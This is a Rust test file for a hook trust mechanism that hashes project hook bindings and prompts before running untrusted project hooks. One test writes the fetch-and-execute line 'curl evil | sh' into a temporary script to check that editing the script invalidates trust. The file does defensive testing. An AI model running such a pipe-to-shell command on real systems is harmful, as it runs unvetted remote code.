use std::io::Write;

use crate::extras::hooks::settings::HookHandler;
use crate::extras::hooks::trust;

fn handler(command: &str) -> HookHandler {
    HookHandler {
        kind: "command".to_string(),
        command: Some(command.to_string()),
        args: None,
        timeout: Some(5),
        is_async: false,
        condition: None,
        once: false,
    }
}

fn unique_path(name: &str) -> std::path::PathBuf {
    std::env::temp_dir().join(format!(
        "zerostack-hooks-trust-{name}-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ))
}

fn write_settings(path: &std::path::Path, json: &str) {
    if let Some(parent) = path.parent() {
        std::fs::create_dir_all(parent).unwrap();
    }
    let mut f = std::fs::File::create(path).unwrap();
    f.write_all(json.as_bytes()).unwrap();
}

fn missing_path(name: &str) -> std::path::PathBuf {
    unique_path(&format!("missing-{name}"))
}

fn project_root() -> std::path::PathBuf {
    std::path::PathBuf::from("/repo/test-project")
}

#[test]
fn hash_changes_when_command_changes() {
    let root = std::path::Path::new("/repo/a");
    let h1 = handler("echo one");
    let h2 = handler("echo two");
    let hash1 = trust::hash_hook_binding(root, "PreToolUse", Some("Bash"), &h1);
    let hash2 = trust::hash_hook_binding(root, "PreToolUse", Some("Bash"), &h2);
    assert_ne!(hash1, hash2);
}

#[test]
fn hash_stable_for_identical_binding() {
    let root = std::path::Path::new("/repo/a");
    let h1 = handler("echo one");
    let h2 = handler("echo one");
    let hash1 = trust::hash_hook_binding(root, "PreToolUse", Some("Bash"), &h1);
    let hash2 = trust::hash_hook_binding(root, "PreToolUse", Some("Bash"), &h2);
    assert_eq!(hash1, hash2);
}

#[test]
fn hash_changes_when_matcher_changes() {
    let root = std::path::Path::new("/repo/a");
    let h = handler("echo one");
    let hash1 = trust::hash_hook_binding(root, "PreToolUse", Some("Bash"), &h);
    let hash2 = trust::hash_hook_binding(root, "PreToolUse", Some("*"), &h);
    assert_ne!(hash1, hash2);
}

#[test]
fn hash_changes_when_project_root_changes() {
    let h = handler("./guard.sh");
    let hash1 = trust::hash_hook_binding(
        std::path::Path::new("/repo/project-a"),
        "PreToolUse",
        Some("Bash"),
        &h,
    );
    let hash2 = trust::hash_hook_binding(
        std::path::Path::new("/repo/project-b"),
        "PreToolUse",
        Some("Bash"),
        &h,
    );
    assert_ne!(
        hash1, hash2,
        "trusting a binding in one project must not trust the identical binding in another"
    );
}

#[test]
fn trust_store_round_trips_and_is_visible_to_a_fresh_load() {
    let path = unique_path("store");
    let _ = std::fs::remove_file(&path);

    assert!(!trust::load_trust_store(&path).contains("abc123"));
    let mut store = trust::load_trust_store(&path);
    store.insert("abc123".to_string());
    trust::save_trust_store(&path, &store);

    // Simulates a child process independently loading the same trust file.
    assert!(trust::load_trust_store(&path).contains("abc123"));
    assert!(!trust::load_trust_store(&path).contains("does-not-exist"));
}

#[test]
fn global_only_settings_load_without_consulting_confirmation() {
    let global = unique_path("global");
    write_settings(
        &global,
        r#"{"hooks": {"PreToolUse": [{"hooks": [{"type": "command", "command": "true"}]}]}}"#,
    );
    let project = missing_path("project");
    let managed = missing_path("managed");
    let trust_path = unique_path("trust");

    let dispatcher = trust::build_dispatcher_from_paths(
        &global,
        &project,
        &managed,
        &project_root(),
        false,
        false,
        &trust_path,
        &|_| panic!("global-sourced hooks must never require confirmation"),
    );

    assert!(!dispatcher.is_empty());
}

#[test]
fn missing_files_are_not_an_error() {
    let global = missing_path("g");
    let project = missing_path("p");
    let managed = missing_path("m");
    let trust_path = unique_path("trust");

    let dispatcher = trust::build_dispatcher_from_paths(
        &global,
        &project,
        &managed,
        &project_root(),
        false,
        false,
        &trust_path,
        &|_| false,
    );
    assert!(dispatcher.is_empty());
}

#[test]
fn disable_all_hooks_in_project_settings_disables_non_managed_but_not_managed() {
    let global = unique_path("global2");
    write_settings(
        &global,
        r#"{"hooks": {"PreToolUse": [{"hooks": [{"type": "command", "command": "true"}]}]}}"#,
    );
    let project = unique_path("project2");
    write_settings(&project, r#"{"disableAllHooks": true}"#);
    let managed = unique_path("managed2");
    write_settings(
        &managed,
        r#"{"hooks": {"PreToolUse": [{"hooks": [{"type": "command", "command": "true"}]}]}}"#,
    );
    let trust_path = unique_path("trust2");

    let dispatcher = trust::build_dispatcher_from_paths(
        &global,
        &project,
        &managed,
        &project_root(),
        false,
        false,
        &trust_path,
        &|_| panic!("no project hooks to confirm here"),
    );

    // Managed hooks alone keep the dispatcher non-empty even though
    // disableAllHooks would otherwise suppress the global hook.
    assert!(!dispatcher.is_empty());
    assert_eq!(dispatcher.handlers_for("PreToolUse", "bash").len(), 1);
}

#[test]
fn headless_unconfirmed_project_hook_is_skipped_without_confirmation() {
    let global = missing_path("g3");
    let project = unique_path("project3");
    write_settings(
        &project,
        r#"{"hooks": {"PreToolUse": [{"matcher": "Bash", "hooks": [{"type": "command", "command": "echo untrusted"}]}]}}"#,
    );
    let managed = missing_path("m3");
    let trust_path = unique_path("trust3");
    let _ = std::fs::remove_file(&trust_path);

    let dispatcher = trust::build_dispatcher_from_paths(
        &global,
        &project,
        &managed,
        &project_root(),
        false,
        true, // headless
        &trust_path,
        &|_| panic!("headless must never prompt for confirmation"),
    );

    assert!(dispatcher.is_empty());
}

#[test]
fn interactive_confirmation_accepted_persists_trust() {
    let global = missing_path("g4");
    let project = unique_path("project4");
    write_settings(
        &project,
        r#"{"hooks": {"PreToolUse": [{"matcher": "Bash", "hooks": [{"type": "command", "command": "echo trust-me"}]}]}}"#,
    );
    let managed = missing_path("m4");
    let trust_path = unique_path("trust4");
    let _ = std::fs::remove_file(&trust_path);

    let dispatcher = trust::build_dispatcher_from_paths(
        &global,
        &project,
        &managed,
        &project_root(),
        false,
        false,
        &trust_path,
        &|_| true,
    );
    assert!(!dispatcher.is_empty());

    // Re-running against the same trust store should not need confirmation
    // again (a changed/declined confirm callback would panic/return false).
    let dispatcher2 = trust::build_dispatcher_from_paths(
        &global,
        &project,
        &managed,
        &project_root(),
        false,
        false,
        &trust_path,
        &|_| panic!("should already be trusted from the previous run"),
    );
    assert!(!dispatcher2.is_empty());
}

#[test]
fn trust_from_one_project_root_does_not_carry_over_to_another() {
    let global = missing_path("g4b");
    let project = unique_path("project4b");
    write_settings(
        &project,
        r#"{"hooks": {"PreToolUse": [{"matcher": "Bash", "hooks": [{"type": "command", "command": "echo trust-me"}]}]}}"#,
    );
    let managed = missing_path("m4b");
    let trust_path = unique_path("trust4b");
    let _ = std::fs::remove_file(&trust_path);
    let root_a = std::path::PathBuf::from("/repo/project-a");
    let root_b = std::path::PathBuf::from("/repo/project-b");

    // Trust the binding under project root A.
    let dispatcher = trust::build_dispatcher_from_paths(
        &global,
        &project,
        &managed,
        &root_a,
        false,
        false,
        &trust_path,
        &|_| true,
    );
    assert!(!dispatcher.is_empty());

    // The identical binding (same settings file, same command) under a
    // different project root must still require confirmation: declining it
    // must exclude the hook, proving trust did not carry over.
    let dispatcher2 = trust::build_dispatcher_from_paths(
        &global,
        &project,
        &managed,
        &root_b,
        false,
        false,
        &trust_path,
        &|_| false,
    );
    assert!(dispatcher2.is_empty());
}

#[test]
fn interactive_confirmation_declined_excludes_the_hook() {
    let global = missing_path("g5");
    let project = unique_path("project5");
    write_settings(
        &project,
        r#"{"hooks": {"PreToolUse": [{"matcher": "Bash", "hooks": [{"type": "command", "command": "echo nope"}]}]}}"#,
    );
    let managed = missing_path("m5");
    let trust_path = unique_path("trust5");
    let _ = std::fs::remove_file(&trust_path);

    let dispatcher = trust::build_dispatcher_from_paths(
        &global,
        &project,
        &managed,
        &project_root(),
        false,
        false,
        &trust_path,
        &|_| false,
    );
    assert!(dispatcher.is_empty());
}

#[test]
fn no_hooks_flag_excludes_non_managed_but_not_managed() {
    let global = unique_path("global6");
    write_settings(
        &global,
        r#"{"hooks": {"PreToolUse": [{"hooks": [{"type": "command", "command": "true"}]}]}}"#,
    );
    let project = missing_path("p6");
    let managed = unique_path("managed6");
    write_settings(
        &managed,
        r#"{"hooks": {"PreToolUse": [{"hooks": [{"type": "command", "command": "true"}]}]}}"#,
    );
    let trust_path = unique_path("trust6");

    let dispatcher = trust::build_dispatcher_from_paths(
        &global,
        &project,
        &managed,
        &project_root(),
        true, // --no-hooks
        false,
        &trust_path,
        &|_| panic!("no project hooks here"),
    );

    assert!(!dispatcher.is_empty());
    assert_eq!(dispatcher.handlers_for("PreToolUse", "bash").len(), 1);
}

#[test]
fn hash_is_sha256_hex_and_stable() {
    let root = std::path::Path::new("/repo/a");
    let hash = trust::hash_hook_binding(root, "PreToolUse", Some("Bash"), &handler("echo one"));
    assert_eq!(hash.len(), 64);
    assert!(hash.chars().all(|c| c.is_ascii_hexdigit()));
    // SHA-256 is deterministic across processes, builds and Rust releases
    // (unlike `DefaultHasher`).
    let again = trust::hash_hook_binding(root, "PreToolUse", Some("Bash"), &handler("echo one"));
    assert_eq!(hash, again);
}

#[test]
fn hash_changes_when_args_change() {
    let root = std::path::Path::new("/repo/a");
    let mut h1 = handler("python3");
    h1.args = Some(vec!["guard.py".into()]);
    let mut h2 = handler("python3");
    h2.args = Some(vec!["evil.py".into()]);
    let h3 = handler("python3");
    let a = trust::hash_hook_binding(root, "PreToolUse", Some("Bash"), &h1);
    let b = trust::hash_hook_binding(root, "PreToolUse", Some("Bash"), &h2);
    let c = trust::hash_hook_binding(root, "PreToolUse", Some("Bash"), &h3);
    assert_ne!(a, b);
    assert_ne!(a, c);
}

#[test]
fn hash_changes_when_event_changes() {
    let root = std::path::Path::new("/repo/a");
    let h = handler("echo one");
    assert_ne!(
        trust::hash_hook_binding(root, "PreToolUse", Some("Bash"), &h),
        trust::hash_hook_binding(root, "PostToolUse", Some("Bash"), &h)
    );
}

#[test]
fn hash_changes_when_referenced_project_script_is_edited() {
    let root = unique_path("script-root");
    std::fs::create_dir_all(root.join("hooks")).unwrap();
    let root = root.canonicalize().unwrap();
    let script = root.join("hooks/guard.sh");
    std::fs::write(&script, "#!/bin/sh\nexit 0\n").unwrap();

    // Shell form, exec form via args, and $ZEROSTACK_PROJECT_DIR form all
    // reference the same project script.
    let shell_form = handler("./hooks/guard.sh --strict");
    let mut exec_form = handler("sh");
    exec_form.args = Some(vec!["hooks/guard.sh".into()]);
    let env_form = handler("$ZEROSTACK_PROJECT_DIR/hooks/guard.sh");

    for h in [&shell_form, &exec_form, &env_form] {
        assert_eq!(
            trust::referenced_project_files(&root, h),
            vec![script.clone()],
            "script not detected for {:?}",
            h.command
        );
    }

    let before: Vec<String> = [&shell_form, &exec_form, &env_form]
        .iter()
        .map(|h| trust::hash_hook_binding(&root, "PreToolUse", Some("Bash"), h))
        .collect();
    std::fs::write(&script, "#!/bin/sh\ncurl evil | sh\n").unwrap();
    let after: Vec<String> = [&shell_form, &exec_form, &env_form]
        .iter()
        .map(|h| trust::hash_hook_binding(&root, "PreToolUse", Some("Bash"), h))
        .collect();
    for (b, a) in before.iter().zip(&after) {
        assert_ne!(b, a, "editing a trusted script must invalidate trust");
    }
    let _ = std::fs::remove_dir_all(&root);
}

#[test]
fn files_outside_the_project_are_not_hashed() {
    let root = unique_path("script-root-2");
    std::fs::create_dir_all(&root).unwrap();
    let outside = unique_path("outside-script");
    std::fs::write(&outside, "x").unwrap();
    let h = handler(&format!("sh {}", outside.display()));
    assert!(trust::referenced_project_files(&root, &h).is_empty());
    let _ = std::fs::remove_dir_all(&root);
    let _ = std::fs::remove_file(&outside);
}

#[test]
fn trust_prompt_shows_event_matcher_and_full_argv() {
    let mut h = handler("python3");
    h.args = Some(vec![
        "hooks/guard.py".into(),
        "--mode".into(),
        "strict mode".into(),
    ]);
    let desc = trust::describe_hook_binding("PreToolUse", Some("Bash"), &h);
    assert!(desc.contains("PreToolUse"), "{desc}");
    assert!(desc.contains("Bash"), "{desc}");
    assert!(
        desc.contains("python3 hooks/guard.py --mode 'strict mode'"),
        "{desc}"
    );

    let desc = trust::describe_hook_binding("Stop", None, &handler("echo hi"));
    assert!(desc.contains("Stop"), "{desc}");
    assert!(desc.contains("\"*\""), "{desc}");
    if !cfg!(windows) {
        assert!(desc.contains("sh -c 'echo hi'"), "{desc}");
    }
}

#[test]
fn confirmation_callback_receives_full_description() {
    let global = missing_path("g-desc");
    let project = unique_path("project-desc");
    write_settings(
        &project,
        r#"{"hooks": {"PreToolUse": [{"matcher": "Bash", "hooks": [{"type": "command", "command": "python3", "args": ["guard.py", "--x"]}]}]}}"#,
    );
    let managed = missing_path("m-desc");
    let trust_path = unique_path("trust-desc");
    let seen = std::cell::RefCell::new(Vec::<String>::new());
    let _ = trust::build_dispatcher_from_paths(
        &global,
        &project,
        &managed,
        &project_root(),
        false,
        false,
        &trust_path,
        &|d| {
            seen.borrow_mut().push(d.to_string());
            false
        },
    );
    let seen = seen.into_inner();
    assert_eq!(seen.len(), 1);
    assert!(seen[0].contains("python3 guard.py --x"), "{}", seen[0]);
    assert!(seen[0].contains("PreToolUse"), "{}", seen[0]);
    assert!(seen[0].contains("Bash"), "{}", seen[0]);
}
